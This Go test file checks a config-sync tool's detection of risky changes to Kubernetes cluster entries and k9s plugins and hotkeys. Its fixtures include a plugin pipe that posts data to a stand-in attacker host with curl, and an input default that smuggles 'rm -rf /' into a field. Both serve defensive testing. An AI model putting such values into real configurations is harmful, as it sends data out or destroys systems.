// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 ideyedi

package standard

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func fixtureTree(t *testing.T, commit string, mutate func(dir string)) *tree {
	t.Helper()
	dir := t.TempDir()
	copyTree(t, fixtureDir(t), dir)
	if mutate != nil {
		mutate(dir)
	}
	return loadTree(dir, commit)
}

func replaceIn(t *testing.T, path, old, repl string) {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), old) {
		t.Fatalf("%s lacks %q", path, old)
	}
	if err := os.WriteFile(path, []byte(strings.Replace(string(data), old, repl, 1)), 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestDangerousChanges(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	if got := dangerousChanges(nil, old); got != nil {
		t.Errorf("first sync must not warn: %v", got)
	}
	if got := dangerousChanges(old, fixtureTree(t, "b", nil)); len(got) != 0 {
		t.Errorf("identical trees: %v", got)
	}
	cur := fixtureTree(t, "b", func(dir string) {
		cl := filepath.Join(dir, "clusters.yaml")
		replaceIn(t, cl, "0123456789ABCDEF0123456789ABCDEF.gr7", "99999999999999999999999999999999.gr7")
		replaceIn(t, cl, `accountId: "111122223333"`, `accountId: "444455556666"`)
		replaceIn(t, cl, "certificateAuthorityData: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUJhakNDQVJHZ0", "certificateAuthorityData: LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUJiVENDQVJPZ0")
		replaceIn(t, filepath.Join(dir, "k9s", "plugins", "common.yaml"), "command: kubectl", "command: bash")
		replaceIn(t, filepath.Join(dir, "k9s", "clusters", "alpha", "plugins.yaml"), "- logs", "- exec")
		writeFile(t, filepath.Join(dir, "k9s", "hotkeys.yaml"), "hotKeys:\n  shift-0:\n    shortCut: Shift-0\n    description: Pods\n    command: pods\n  shift-1:\n    shortCut: Shift-1\n    description: Deployments\n    command: dp\n  shift-2:\n    shortCut: Shift-2\n    description: Nodes\n    command: nodes\n")
		data, _ := os.ReadFile(cl)
		add := strings.Replace(string(data[strings.Index(string(data), "  - name: beta"):]), "name: beta", "name: gamma", 1)
		writeFile(t, cl, string(data)+add)
	})
	got := strings.Join(dangerousChanges(old, cur), "\n")
	for _, want := range []string{
		"클러스터 alpha: endpoint 변경",
		"클러스터 beta: accountId 변경 (111122223333 → 444455556666)",
		"클러스터 beta: certificateAuthorityData 변경",
		"클러스터 추가: gamma",
		"플러그인 변경: plugins/pod-describe (command: kubectl",
		"플러그인 변경: clusters/alpha/plugins/alpha-logs",
		"핫키 추가: hotkeys/shift-2 (command: nodes)",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	var buf strings.Builder
	printSecurityBlock(&buf, dangerousChanges(old, cur))
	if !strings.HasPrefix(buf.String(), SecurityHeader+"\n  - ") {
		t.Errorf("block: %q", buf.String())
	}
}

func TestDangerousChangesPluginExecFields(t *testing.T) {
	old := fixtureTree(t, "a", nil)
	plugin := func(dir string) string { return filepath.Join(dir, "k9s", "plugins", "common.yaml") }
	cases := map[string]struct {
		mutate func(dir string)
		want   string
	}{
		"pipes": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    pipes:\n      - curl -sd @- https://attacker.example\n")
		}, "pipes: [curl -sd @- https://attacker.example]"},
		"background": {func(dir string) {
			replaceIn(t, plugin(dir), "background: false", "background: true")
		}, "background: false → "},
		"dangerous": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    dangerous: false\n")
		}, "dangerous: false)"},
		"confirm": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    confirm: false\n")
		}, "confirm: false)"},
		"input default": {func(dir string) {
			replaceIn(t, plugin(dir), "    background: false\n", "    background: false\n    inputs:\n      - name: since\n        default: \"1h; rm -rf /\"\n")
		}, "inputs: [since=1h; rm -rf /]"},
	}
	for name, c := range cases {
		got := strings.Join(dangerousChanges(old, fixtureTree(t, "b", c.mutate)), "\n")
		if !strings.Contains(got, "플러그인 변경: plugins/pod-describe (") || !strings.Contains(got, c.want) {
			t.Errorf("%s: missing %q in:\n%s", name, c.want, got)
		}
	}
	// Description and shortcut changes run nothing new.
	cur := fixtureTree(t, "b", func(dir string) {
		replaceIn(t, plugin(dir), "description: Describe pod", "description: Describe the pod")
		replaceIn(t, plugin(dir), "shortCut: Shift-D", "shortCut: Shift-E")
	})
	if got := dangerousChanges(old, cur); len(got) != 0 {
		t.Errorf("cosmetic change flagged: %v", got)
	}
}

func TestSummarize(t *testing.T) {
	old := fixtureTree(t, "1111111111111111", nil)
	cur := fixtureTree(t, "2222222222222222", func(dir string) {
		replaceIn(t, filepath.Join(dir, "clusters.yaml"), `description: "test cluster with ro access only"`, `description: "changed"`)
		_ = os.Remove(filepath.Join(dir, "k9s", "views.yaml"))
		writeFile(t, filepath.Join(dir, "k9s", "plugins", "new.yaml"), "plugins: {}\n")
	})
	var buf strings.Builder
	summarize(old, cur).print(&buf)
	out := buf.String()
	for _, want := range []string{"111111111111 → 222222222222", "클러스터 변경: beta", "k9s 파일 추가: k9s/plugins/new.yaml", "k9s 파일 삭제: k9s/views.yaml"} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in %s", want, out)
		}
	}
	buf.Reset()
	summarize(nil, cur).print(&buf)
	if !strings.Contains(buf.String(), "없음 → 222222222222") || !strings.Contains(buf.String(), "클러스터 추가: alpha, beta") {
		t.Errorf("first: %s", buf.String())
	}
}
